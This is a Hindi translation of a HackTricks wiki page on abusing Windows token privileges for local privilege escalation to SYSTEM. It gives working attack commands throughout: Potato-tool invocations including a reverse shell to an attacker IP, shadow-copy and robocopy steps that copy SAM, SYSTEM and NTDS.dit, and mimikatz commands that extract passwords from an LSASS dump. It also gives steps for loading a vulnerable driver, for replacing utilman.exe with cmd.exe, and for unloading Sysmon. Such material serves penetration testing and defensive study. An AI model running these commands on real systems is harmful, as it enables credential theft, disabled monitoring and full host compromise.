# <span class="translation-source-anchor" id="abusing-tokens"></span>टोकन का दुरुपयोग

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="tokens"></span>टोकन

यदि आप **नहीं जानते कि Windows Access Tokens क्या हैं** , तो आगे बढ़ने से पहले यह पृष्ठ पढ़ें:


{{#ref}}
access-tokens.md
{{#endref}}

**आपके पास पहले से मौजूद टोकनों का दुरुपयोग करके विशेषाधिकार बढ़ाना संभव हो सकता है।**

### SeImpersonatePrivilege

यह विशेषाधिकार किसी प्रक्रिया को किसी टोकन का प्रतिरूपण करने की अनुमति देता है (लेकिन उसे बनाने की नहीं), बशर्ते वह उस टोकन का हैंडल प्राप्त कर सके। किसी Windows सेवा (DCOM) से एक विशेषाधिकार-युक्त टोकन प्राप्त किया जा सकता है, उसे किसी एक्सप्लॉइट के विरुद्ध NTLM प्रमाणीकरण करने के लिए प्रेरित करके, जिससे बाद में SYSTEM विशेषाधिकारों के साथ कोई प्रक्रिया चलाना संभव हो जाता है।<sup>[[2]](#references)</sup> इस तकनीक का उपयोग [JuicyPotato](https://github.com/ohpe/juicy-potato) जैसे टूल से किया जा सकता है, [RogueWinRM](https://github.com/antonioCoco/RogueWinRM) (जिसके लिए WinRM का अक्षम होना आवश्यक है), [SweetPotato](https://github.com/CCob/SweetPotato), और [PrintSpoofer](https://github.com/itm4n/PrintSpoofer)।

केवल लूपबैक पर उपलब्ध कोई वेब एप्लिकेशन, जब कोई स्थानीय उपयोगकर्ता ऐसे प्रमाणीकृत एंडपॉइंट तक पहुँच सकता है जो अधिक विशेषाधिकार वाली पहचान के अंतर्गत कॉलर द्वारा चुने गए URL पर अनुरोध करता हो, तो दबाव डालने का एक अलग संभावित रास्ता हो सकता है। एंडपॉइंट के प्राधिकरण और URL प्रतिबंधों, वास्तव में आउटबाउंड अनुरोध करने वाले क्लाइंट की पहचान और प्रमाणीकरण व्यवहार, तथा इस बात की समीक्षा करें कि क्या वह क्लाइंट कम विशेषाधिकार वाले उपयोगकर्ता के नियंत्रण वाले लिसनर तक पहुँच सकता है। सक्षम `SeImpersonatePrivilege`, IIS लिसनर, या URL-fetch पैरामीटर—इनमें से कोई भी अकेले विशेषाधिकार-युक्त टोकन या विशेषाधिकार बढ़ाने का रास्ता सिद्ध नहीं करता। इस समीक्षा को निष्क्रिय रखें; जानकारी जुटाते समय दबाव डालने वाले अनुरोध न भेजें। Microsoft के [क्लाइंट प्रतिरूपण](https://learn.microsoft.com/en-us/windows/win32/secauthz/client-impersonation) और [IIS एप्लिकेशन-पूल पहचान](https://learn.microsoft.com/en-us/iis/manage/configuring-security/application-pool-identities) संबंधी दस्तावेज़ देखें।

आधुनिक ऑपरेटरों के लिए टिप्पणियाँ:

- **JuicyPotato पुराना टूल है**: Windows 10 1809+/Server 2019+ पर, कौन-सा RPC/COM इंटरफ़ेस अब भी पहुँच योग्य है, इसके अनुसार **GodPotato**, **SigmaPotato**, **PrintNotifyPotato**, **RoguePotato**, **SharpEfsPotato/EfsPotato**, या **PrintSpoofer** को प्राथमिकता दें।
- यदि आपने **`LOCAL SERVICE`** या **`NETWORK SERVICE`** के रूप में चल रही किसी सेवा से समझौता किया है और `whoami /priv` में `SeImpersonatePrivilege`/`SeAssignPrimaryTokenPrivilege` के बिना **फ़िल्टर किया हुआ टोकन** दिखाई देता है, तो पहले खाते का **डिफ़ॉल्ट विशेषाधिकार-समूह** पुनः प्राप्त करें (उदाहरण के लिए **FullPowers** से), और उसके बाद potato परिवार के टूल फिर से आज़माएँ।<sup>[[3]](#references)</sup>
- कुछ नए फ़ोर्क मूल टूल की तुलना में ऑपरेटरों के लिए अधिक सुविधाजनक हैं। उदाहरण के लिए, **SigmaPotato** रिफ्लेक्शन/मेमोरी में निष्पादन और आधुनिक Windows के साथ अनुकूलता जोड़ता है, जबकि **PrintNotifyPotato** PrintNotify COM सेवा का दुरुपयोग करता है और क्लासिक Spooler पथ अक्षम होने पर अक्सर उपयोगी होता है।

```cmd
FullPowers.exe -c "cmd /c whoami /priv" -z
GodPotato.exe -cmd "cmd /c whoami"
SigmaPotato.exe --revshell <ip> <port>
PrintNotifyPotato.exe whoami
```


{{#ref}}
roguepotato-and-printspoofer.md
{{#endref}}


{{#ref}}
juicypotato.md
{{#endref}}

### SeAssignPrimaryPrivilege

यह **SeImpersonatePrivilege** से बहुत मिलता-जुलता है; विशेषाधिकार-युक्त टोकन पाने के लिए यह **वही तरीका** इस्तेमाल करेगा।\
इसके बाद, यह विशेषाधिकार किसी नई/निलंबित प्रक्रिया को **प्राथमिक टोकन असाइन करने** की अनुमति देता है। विशेषाधिकार-युक्त प्रतिरूपण टोकन के साथ आप एक प्राथमिक टोकन प्राप्त कर सकते हैं (DuplicateTokenEx)।\
इस टोकन के साथ, आप 'CreateProcessAsUser' का उपयोग करके एक **नई प्रक्रिया** बना सकते हैं या किसी प्रक्रिया को निलंबित अवस्था में बनाकर **टोकन सेट** कर सकते हैं (आम तौर पर, किसी चल रही प्रक्रिया का प्राथमिक टोकन संशोधित नहीं किया जा सकता)।<sup>[[2]](#references)</sup>

### SeTcbPrivilege

यदि आपने यह टोकन सक्षम किया है, तो आप क्रेडेंशियल जाने बिना किसी अन्य उपयोगकर्ता के लिए **KERB_S4U_LOGON** का उपयोग करके **प्रतिरूपण टोकन** प्राप्त कर सकते हैं, टोकन में **कोई भी समूह जोड़** सकते हैं (व्यवस्थापक), टोकन का **अखंडता स्तर** "**मध्यम**" पर सेट कर सकते हैं, और यह टोकन **वर्तमान थ्रेड** को असाइन कर सकते हैं (SetThreadToken)।<sup>[[2]](#references)</sup>

### SeBackupPrivilege

इस विशेषाधिकार के कारण सिस्टम किसी भी फ़ाइल के लिए **सभी पठन पहुँच** नियंत्रण प्रदान करता है (केवल पठन कार्रवाइयों तक सीमित)। इसका उपयोग रजिस्ट्री से स्थानीय Administrator खातों के **पासवर्ड हैश पढ़ने** के लिए किया जाता है, जिसके बाद हैश के साथ "**psexec**" या "**wmiexec**" जैसे टूल इस्तेमाल किए जा सकते हैं (Pass-the-Hash तकनीक)। हालाँकि, यह तकनीक दो स्थितियों में विफल हो जाती है: जब Local Administrator खाता अक्षम हो, या जब ऐसी नीति लागू हो जो दूरस्थ रूप से कनेक्ट होने वाले Local Administrators से व्यवस्थापकीय अधिकार हटा देती हो।<sup>[[2]](#references)</sup>\
व्यवहार में, सबसे भरोसेमंद अंतर्निहित कार्यप्रवाह आम तौर पर **VSS + `robocopy /b`** होता है: एक शैडो कॉपी बनाएँ/उपलब्ध कराएँ, फिर फ़ाइल ACL को बायपास करते हुए **बैकअप मोड** में `SAM`/`SYSTEM` या `NTDS.dit` कॉपी करें।<sup>[[4]](#references)</sup>

```cmd
:: shadow.txt
set context persistent nowriters
add volume c: alias tk
create
expose %tk% z:

:: then copy sensitive files from the snapshot
diskshadow /s shadow.txt
robocopy /b z:\Windows\System32\Config C:\temp SAM SYSTEM SECURITY
robocopy /b z:\Windows\NTDS C:\temp ntds.dit
```

आप इस विशेषाधिकार का **दुरुपयोग** इस तरह कर सकते हैं:

- [https://github.com/Hackplayers/PsCabesha-tools/blob/master/Privesc/Acl-FullControl.ps1](https://github.com/Hackplayers/PsCabesha-tools/blob/master/Privesc/Acl-FullControl.ps1)
- [https://github.com/giuliano108/SeBackupPrivilege/tree/master/SeBackupPrivilegeCmdLets/bin/Debug](https://github.com/giuliano108/SeBackupPrivilege/tree/master/SeBackupPrivilegeCmdLets/bin/Debug)
- [https://www.youtube.com/watch?v=IfCysW0Od8w\&t=2610\&ab_channel=IppSec](https://www.youtube.com/watch?v=IfCysW0Od8w&t=2610&ab_channel=IppSec) में **IppSec** को फ़ॉलो करके
- या यहाँ दिए गए **Backup Operators के साथ विशेषाधिकार बढ़ाने** वाले अनुभाग में बताए अनुसार:


{{#ref}}
../active-directory-methodology/privileged-groups-and-token-privileges.md
{{#endref}}

### SeRestorePrivilege

यह विशेषाधिकार फ़ाइल की Access Control List (ACL) की परवाह किए बिना, किसी भी सिस्टम फ़ाइल तक **लेखन पहुँच** की अनुमति देता है। इससे विशेषाधिकार बढ़ाने के कई रास्ते खुलते हैं, जिनमें **सेवाओं को संशोधित** करने, DLL Hijacking करने और कई अन्य तकनीकों के साथ Image File Execution Options के ज़रिए **डीबगर** सेट करने की क्षमता शामिल है।<sup>[[2]](#references)</sup>

### SeCreateTokenPrivilege

SeCreateTokenPrivilege एक शक्तिशाली अनुमति है, जो विशेष रूप से तब उपयोगी होती है जब किसी उपयोगकर्ता के पास टोकन का प्रतिरूपण करने की क्षमता हो, लेकिन SeImpersonatePrivilege न होने पर भी। यह क्षमता ऐसे टोकन का प्रतिरूपण करने की योग्यता पर निर्भर करती है जो उसी उपयोगकर्ता का प्रतिनिधित्व करता हो और जिसका अखंडता स्तर वर्तमान प्रक्रिया के स्तर से अधिक न हो।<sup>[[2]](#references)</sup>

**मुख्य बिंदु:**

- **SeImpersonatePrivilege के बिना प्रतिरूपण:** विशिष्ट परिस्थितियों में टोकन का प्रतिरूपण करके EoP के लिए SeCreateTokenPrivilege का लाभ उठाना संभव है।
- **टोकन प्रतिरूपण की शर्तें:** सफल प्रतिरूपण के लिए, लक्ष्य टोकन उसी उपयोगकर्ता का होना चाहिए और उसका अखंडता स्तर प्रतिरूपण का प्रयास करने वाली प्रक्रिया के अखंडता स्तर से कम या उसके बराबर होना चाहिए।
- **प्रतिरूपण टोकन बनाना और संशोधित करना:** उपयोगकर्ता एक प्रतिरूपण टोकन बना सकते हैं और उसमें किसी विशेषाधिकार-प्राप्त समूह का SID (सुरक्षा पहचानकर्ता) जोड़कर उसे अधिक सक्षम बना सकते हैं।

### SeLoadDriverPrivilege

यह विशेषाधिकार किसी प्रक्रिया को विशिष्ट `ImagePath` और `Type` मानों वाली रजिस्ट्री प्रविष्टि बनाकर **डिवाइस ड्राइवर लोड और अनलोड** करने की अनुमति देता है। चूँकि `HKLM` (HKEY_LOCAL_MACHINE) में सीधे लिखने की पहुँच प्रतिबंधित है, इसलिए इसके बजाय `HKCU` (HKEY_CURRENT_USER) का उपयोग किया जा सकता है। हालाँकि, `HKCU` प्रविष्टि को कर्नेल के लिए ड्राइवर कॉन्फ़िगरेशन के रूप में पहचानने योग्य बनाने के लिए एक विशिष्ट पथ आवश्यक है।<sup>[[2]](#references)</sup>

आधुनिक समय में इसका दुरुपयोग आमतौर पर **BYOVD** (अपना स्वयं का संवेदनशील ड्राइवर लाएँ) के रूप में किया जाता है: एक **हस्ताक्षरित लेकिन संवेदनशील** कर्नेल ड्राइवर लोड करें और फिर सुरक्षा उपायों को निष्क्रिय करने या कर्नेल कोड निष्पादन तक पहुँचने के लिए उसके IOCTL का उपयोग करें। ध्यान रखें कि Windows 11/Server के हालिया बिल्ड में **Microsoft की संवेदनशील ड्राइवर ब्लॉकलिस्ट** और/या **HVCI/Memory Integrity** अक्सर पुराने सार्वजनिक तरीकों को निष्क्रिय कर देते हैं, इसलिए `szkg64.sys`-जैसे पुराने उदाहरण अब हर स्थिति में भरोसेमंद नहीं हैं।

यह पथ `\Registry\User\<RID>\System\CurrentControlSet\Services\DriverName` है, जहाँ `<RID>` वर्तमान उपयोगकर्ता का Relative Identifier है। `HKCU` के भीतर यह पूरा पथ बनाना होगा और दो मान सेट करने होंगे:<sup>[[2]](#references)</sup>

- `ImagePath`, जो निष्पादित की जाने वाली बाइनरी का पथ है
- `Type`, जिसका मान `SERVICE_KERNEL_DRIVER` (`0x00000001`) है।

**अनुसरण करने के चरण:**

1. लिखने की पहुँच प्रतिबंधित होने के कारण `HKLM` के बजाय `HKCU` का उपयोग करें।
2. `HKCU` के भीतर पथ `\Registry\User\<RID>\System\CurrentControlSet\Services\DriverName` बनाएँ, जहाँ `<RID>` वर्तमान उपयोगकर्ता का Relative Identifier है।
3. `ImagePath` को बाइनरी के निष्पादन पथ पर सेट करें।
4. `Type` को `SERVICE_KERNEL_DRIVER` (`0x00000001`) पर सेट करें।

```python
# Example Python code to set the registry values
import winreg as reg

# Define the path and values
path = r'Software\YourPath\System\CurrentControlSet\Services\DriverName' # Adjust 'YourPath' as needed
key = reg.OpenKey(reg.HKEY_CURRENT_USER, path, 0, reg.KEY_WRITE)
reg.SetValueEx(key, "ImagePath", 0, reg.REG_SZ, "path_to_binary")
reg.SetValueEx(key, "Type", 0, reg.REG_DWORD, 0x00000001)
reg.CloseKey(key)
```

इस विशेषाधिकार का दुरुपयोग करने के और तरीके [https://www.ired.team/offensive-security-experiments/active-directory-kerberos-abuse/privileged-accounts-and-token-privileges#seloaddriverprivilege](https://www.ired.team/offensive-security-experiments/active-directory-kerberos-abuse/privileged-accounts-and-token-privileges#seloaddriverprivilege) में

### SeTakeOwnershipPrivilege

यह **SeRestorePrivilege** के समान है। इसका मुख्य कार्य किसी प्रक्रिया को **किसी ऑब्जेक्ट का स्वामित्व ग्रहण करने** की अनुमति देना है, जिससे WRITE_OWNER पहुँच अधिकार देकर स्पष्ट विवेकाधीन पहुँच की आवश्यकता को दरकिनार किया जा सकता है। इस प्रक्रिया में पहले लिखने के उद्देश्य से लक्षित रजिस्ट्री कुंजी का स्वामित्व हासिल किया जाता है, फिर लिखने की अनुमति देने के लिए DACL बदली जाती है।<sup>[[2]](#references)</sup>

```bash
takeown /f 'C:\some\file.txt' #Now the file is owned by you
icacls 'C:\some\file.txt' /grant <your_username>:F #Now you have full access
# Use this with files that might contain credentials such as
%WINDIR%\repair\sam
%WINDIR%\repair\system
%WINDIR%\repair\software
%WINDIR%\repair\security
%WINDIR%\system32\config\security.sav
%WINDIR%\system32\config\software.sav
%WINDIR%\system32\config\system.sav
%WINDIR%\system32\config\SecEvent.Evt
%WINDIR%\system32\config\default.sav
c:\inetpub\wwwwroot\web.config
```

### SeDebugPrivilege

यह विशेषाधिकार **अन्य प्रक्रियाओं को डीबग करने** की अनुमति देता है, जिसमें उनकी मेमोरी को पढ़ना और उसमें लिखना भी शामिल है। इस विशेषाधिकार से मेमोरी इंजेक्शन की कई रणनीतियाँ अपनाई जा सकती हैं, जो अधिकांश एंटीवायरस और होस्ट घुसपैठ रोकथाम समाधानों से बच निकलने में सक्षम हैं।<sup>[[2]](#references)</sup>

आधुनिक Windows में ध्यान रखें कि `SeDebugPrivilege` आमतौर पर **गैर-संरक्षित SYSTEM प्रक्रियाओं** को खोलने और उनके टोकन की प्रतिलिपि बनाने के लिए पर्याप्त है, लेकिन यह गारंटी **नहीं** देता कि आप **LSASS** तक पहुँच सकते हैं। यदि **RunAsPPL / LSA Protection** सक्षम है, तो गैर-संरक्षित प्रक्रियाएँ `SeDebugPrivilege` होने पर भी LSASS को पढ़ या उसमें इंजेक्ट नहीं कर सकतीं। ऐसी स्थिति में, किसी अन्य गैर-PPL SYSTEM प्रक्रिया से टोकन चुराएँ, या यह मानने के बजाय कि `procdump` काम करेगा, PPL बायपास/BYOVD के साथ संयोजन करें। `SeDebugPrivilege` + `SeImpersonatePrivilege` का उपयोग करके टोकन की पूरी प्रतिलिपि बनाने का उदाहरण देखने के लिए [यह पृष्ठ](sedebug-+-seimpersonate-copy-token.md) देखें।

#### <span class="translation-source-anchor" id="dump-memory"></span>मेमोरी डंप करें

किसी प्रक्रिया की **मेमोरी कैप्चर करने** के लिए [SysInternals Suite](https://docs.microsoft.com/en-us/sysinternals/downloads/sysinternals-suite) का [ProcDump](https://docs.microsoft.com/en-us/sysinternals/downloads/procdump) उपयोग किया जा सकता है। विशेष रूप से, यह **Local Security Authority Subsystem Service (**[**LSASS**](https://en.wikipedia.org/wiki/Local_Security_Authority_Subsystem_Service)**)** प्रक्रिया पर लागू हो सकता है, जो किसी उपयोगकर्ता के सिस्टम में सफलतापूर्वक लॉग इन करने के बाद उसके क्रेडेंशियल संग्रहीत करने के लिए ज़िम्मेदार होती है।

इसके बाद, पासवर्ड प्राप्त करने के लिए आप इस डंप को mimikatz में लोड कर सकते हैं:

```
mimikatz.exe
mimikatz # log
mimikatz # sekurlsa::minidump lsass.dmp
mimikatz # sekurlsa::logonpasswords
```

पहले से सहेजा गया, पढ़ने योग्य LSASS डंप उपलब्ध हो सकता है, भले ही मौजूदा खाते के पास लाइव, संरक्षित प्रक्रिया को कैप्चर करने की अनुमति न हो। डंप फ़ाइल या इसी तरह नामित संग्रह को केवल एक सुराग मानें: पहुँच और सामग्री की पुष्टि करें, फिर जाँचें कि उससे प्राप्त कोई क्रेडेंशियल अब भी मान्य है या नहीं और क्या वह उच्च-विशेषाधिकार वाला संदर्भ प्रदान करता है। केवल फ़ाइल नाम से यह साबित नहीं होता कि किसी संग्रह में डंप है या क्रेडेंशियल दोबारा इस्तेमाल किए जा सकते हैं।

#### <span class="translation-source-anchor" id="rce"></span>रिमोट कोड निष्पादन (RCE)

यदि आप `NT SYSTEM` शेल प्राप्त करना चाहते हैं, तो आप इसका उपयोग कर सकते हैं:

- [**SeDebugPrivilege-एक्सप्लॉइट (C++)**](https://github.com/bruno-1337/SeDebugPrivilege-Exploit)
- [**SeDebugPrivilege PoC (C#)**](https://github.com/daem0nc0re/PrivFu/tree/main/PrivilegedOperations/SeDebugPrivilegePoC)
- [**psgetsys.ps1 (पावरशेल स्क्रिप्ट)**](https://raw.githubusercontent.com/decoder-it/psgetsystem/master/psgetsys.ps1)

```bash
# Get the PID of a process running as NT SYSTEM
import-module psgetsys.ps1; [MyProcess]::CreateProcessFromParent(<system_pid>,<command_to_execute>)
```

### SeManageVolumePrivilege

यह अधिकार (वॉल्यूम रखरखाव कार्य करना) विशेषाधिकार-युक्त वॉल्यूम संचालन में मदद कर सकता है, लेकिन इससे अपने-आप पढ़ने योग्य रॉ-वॉल्यूम हैंडल या मनमानी फ़ाइलों तक पहुँच की गारंटी नहीं मिलती। डिवाइस ACL, टोकन की स्थिति, Windows संस्करण और अनुरोधित कार्रवाई—ये सभी अब भी मायने रखते हैं। इसके बजाय, अनुमत वॉल्यूम-नियंत्रण कार्रवाई फ़ाइल सिस्टम ACL बदल सकती है; यह बदलाव करने वाली और संभावित रूप से पूरे वॉल्यूम को प्रभावित करने वाली कार्रवाई है। CA होस्ट पर, प्रमाणपत्र के दुरुपयोग के लिए उपयोग योग्य निजी-कुंजी सामग्री तक पहुँच भी आवश्यक है, और EFS-संरक्षित फ़ाइलों के लिए अब भी अधिकृत डिक्रिप्शन या रिकवरी कुंजी की आवश्यकता होती है। विस्तृत पूर्वापेक्षाएँ नीचे देखें।<sup>[[5]](#references)</sup>

विस्तृत तकनीकें और शमन उपाय देखें:

{{#ref}}
semanagevolume-perform-volume-maintenance-tasks.md
{{#endref}}

## <span class="translation-source-anchor" id="check-privileges"></span>विशेषाधिकारों की जाँच करें

```
whoami /priv
```

**Disabled के रूप में दिखने वाले टोकन** आम तौर पर सक्षम किए जा सकते हैं, इसलिए आप अक्सर _Enabled_ और _Disabled_—दोनों विशेषाधिकारों का दुरुपयोग कर सकते हैं।

### <span class="translation-source-anchor" id="enable-all-the-tokens"></span>सभी टोकन सक्षम करें

यदि आपके पास अक्षम विशेषाधिकार हैं, तो सभी टोकन सक्षम करने के लिए [**EnableAllTokenPrivs.ps1**](https://raw.githubusercontent.com/fashionproof/EnableAllTokenPrivs/master/EnableAllTokenPrivs.ps1) स्क्रिप्ट का उपयोग कर सकते हैं:

```bash
.\EnableAllTokenPrivs.ps1
whoami /priv
```

या इस [**पोस्ट**](https://www.leeholmes.com/adjusting-token-privileges-in-powershell/) में शामिल **स्क्रिप्ट** का।

## <span class="translation-source-anchor" id="table"></span>तालिका

टोकन विशेषाधिकारों की पूरी चीटशीट [https://github.com/gtworek/Priv2Admin](https://github.com/gtworek/Priv2Admin) पर है, नीचे दिए गए सारांश में केवल विशेषाधिकार का उपयोग करके एडमिन सत्र प्राप्त करने या संवेदनशील फ़ाइलें पढ़ने के सीधे तरीकों की सूची होगी।<sup>[[1]](#references)</sup>

| विशेषाधिकार                  | प्रभाव      | टूल                    | निष्पादन पथ                                                                                                                                                                                                                                                                                                                                     | टिप्पणियाँ                                                                                                                                                                                                                                                                                                                        |
| -------------------------- | ----------- | ----------------------- | -------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- | ------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------ |
| **`SeAssignPrimaryToken`** | _**एडमिन**_ | तृतीय-पक्ष टूल          | _"यह उपयोगकर्ता को टोकन का प्रतिरूपण करने और potato.exe, rottenpotato.exe तथा juicypotato.exe जैसे टूल का इस्तेमाल करके nt system तक विशेषाधिकार बढ़ाने की अनुमति देगा"_                                                                                                                                                                                                      | अपडेट के लिए [Aurélien Chalot](https://twitter.com/Defte_) का धन्यवाद। जल्द ही इसे और नुस्खे-जैसे रूप में दोबारा लिखने की कोशिश करूँगा।                                                                                                                                                                                         |
| **`SeBackup`**             | **खतरा**  | _**अंतर्निहित कमांड**_ | `robocopy /b` या SeBackup-सक्षम विशेष कॉपी हेल्पर से संवेदनशील फ़ाइलें पढ़ें।                                                                                                                                                                                                                                                                 | <p>- `SAM`/`SYSTEM`, `SECURITY`, `NTDS.dit` और कभी-कभी `%WINDIR%\MEMORY.DMP` के लिए बढ़िया।<br><br>- `robocopy` सुविधाजनक है, लेकिन लॉक की गई/खुली फ़ाइलों के लिए समर्पित SeBackup cmdlets/APIs अक्सर अधिक लचीले होते हैं।</p>                                                                                                   |
| **`SeCreateToken`**        | _**एडमिन**_ | तृतीय-पक्ष टूल          | `NtCreateToken` से मनमाना टोकन बनाएँ, जिसमें स्थानीय एडमिन अधिकार शामिल हों।                                                                                                                                                                                                                                                                          |                                                                                                                                                                                                                                                                                                                                |
| **`SeDebug`**              | _**एडमिन**_ | **PowerShell**          | किसी **गैर-PPL** SYSTEM टोकन की प्रतिलिपि बनाएँ या किसी गैर-संरक्षित प्रक्रिया से मेमोरी डंप करें।                                                                                                                                                                                                                                                                 | <p>यदि RunAsPPL/LSA Protection सक्षम है, तो LSASS डंप करना आमतौर पर अवरुद्ध होता है।</p><p>स्क्रिप्ट [FuzzySecurity](https://github.com/FuzzySecurity/PowerShell-Suite/blob/master/Conjure-LSASS.ps1) पर मिलेगी।</p>                                                                                                               |
| **`SeImpersonate`**        | _**एडमिन**_ | तृतीय-पक्ष टूल          | SYSTEM को स्पॉन करने के लिए **Potato परिवार** / नामित-पाइप प्रतिरूपण का उपयोग करें (`PrintSpoofer`, `RoguePotato`, `GodPotato`, `SigmaPotato`, `PrintNotifyPotato` आदि)।                                                                                                                                                                                    | <p>IIS APPPOOL, MSSQL, शेड्यूल किए गए टास्क जैसे सर्विस अकाउंट्स से, या ऐसे किसी भी संदर्भ में जहाँ पहले से `SeImpersonatePrivilege` हो, यह सबसे व्यावहारिक है।</p>                                                                                                                                                                            |
| **`SeLoadDriver`**         | _**एडमिन**_ | तृतीय-पक्ष टूल          | <p>1. हस्ताक्षरित लेकिन असुरक्षित कर्नेल ड्राइवर लोड करें (BYOVD)<br>2. कर्नेल R/W पाने, सुरक्षा टूलिंग अक्षम करने या SYSTEM तक विशेषाधिकार बढ़ाने के लिए ड्राइवर के IOCTL का उपयोग करें<br><br>वैकल्पिक रूप से, इस विशेषाधिकार का उपयोग <code>fltMC</code> अंतर्निहित कमांड से सुरक्षा-संबंधी ड्राइवर अनलोड करने के लिए किया जा सकता है, जैसे <code>fltMC sysmondrv</code></p>                     | <p>जैसे पुराने सार्वजनिक ड्राइवर <code>szkg64.sys</code> को आधुनिक Windows में असुरक्षित-ड्राइवर ब्लॉकलिस्ट / HVCI द्वारा लगातार ब्लॉक किया जा रहा है।</p>                                                                                                                                                                               |
| **`SeRestore`**            | _**एडमिन**_ | **पावरशेल**          | <p>1. SeRestore विशेषाधिकार मौजूद होने पर PowerShell/ISE लॉन्च करें।<br>2. <a href="https://github.com/gtworek/PSBits/blob/master/Misc/EnableSeRestorePrivilege.ps1">Enable-SeRestorePrivilege</a> से विशेषाधिकार सक्षम करें)।<br>3. utilman.exe का नाम बदलकर utilman.old करें<br>4. cmd.exe का नाम बदलकर utilman.exe करें<br>5. कंसोल लॉक करें और Win+U दबाएँ</p> | <p>कुछ AV सॉफ़्टवेयर इस हमले का पता लगा सकते हैं।</p><p>वैकल्पिक तरीका इसी विशेषाधिकार का उपयोग करके "Program Files" में संग्रहीत सर्विस बाइनरी बदलने पर निर्भर करता है</p>                                                                                                                                                            |
| **`SeTakeOwnership`**      | _**एडमिन**_ | _**अंतर्निहित कमांड**_ | <p>1. <code>takeown.exe /f "%windir%\system32"</code><br>2. <code>icacls.exe "%windir%\system32" /grant "%username%":F</code><br>3. cmd.exe का नाम बदलकर utilman.exe करें<br>4. कंसोल लॉक करें और Win+U दबाएँ</p>                                                                                                                                       | <p>कुछ AV सॉफ़्टवेयर इस हमले का पता लगा सकते हैं।</p><p>वैकल्पिक तरीका इसी विशेषाधिकार का उपयोग करके "Program Files" में संग्रहीत सर्विस बाइनरी बदलने पर निर्भर करता है।</p>                                                                                                                                                           |
| **`SeTcb`**                | _**एडमिन**_ | तृतीय-पक्ष टूल          | <p>लोकल एडमिन अधिकार शामिल करने के लिए टोकन में बदलाव करें। इसके लिए SeImpersonate की आवश्यकता हो सकती है।</p><p>पुष्टि की जानी है।</p>                                                                                                                                                                                                                                     |                                                                                                                                                                                                                                                                                                                                |

## <span class="translation-source-anchor" id="references"></span>संदर्भ

- [1] [gtworek/Priv2Admin - Windows विशेषाधिकारों से एडमिन तक पहुँचने के एक्सप्लॉइटेशन पथ](https://github.com/gtworek/Priv2Admin)
- [2] [LPE के लिए टोकन विशेषाधिकारों का दुरुपयोग](https://github.com/hatRiot/token-priv/blob/master/abusing_token_eop_1.0.txt)
- [3] [itm4n – मेरे विशेषाधिकार मुझे वापस दो! कृपया?](https://itm4n.github.io/localservice-privileges/)
- [4] [Microsoft – Robocopy (`/b` बैकअप मोड फ़ाइल/फ़ोल्डर ACL जाँच को बायपास करता है)](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/robocopy)
- [5] [Microsoft – वॉल्यूम रखरखाव कार्य करें (SeManageVolumePrivilege)](https://learn.microsoft.com/previous-versions/windows/it-pro/windows-10/security/threat-protection/security-policy-settings/perform-volume-maintenance-tasks)
- [6] [0xdf – HTB: Certificate (SeManageVolumePrivilege → CA कुंजी का निष्कासन → Golden Certificate)](https://0xdf.gitlab.io/2025/10/04/htb-certificate.html)

{{#include ../../banners/hacktricks-training.md}}
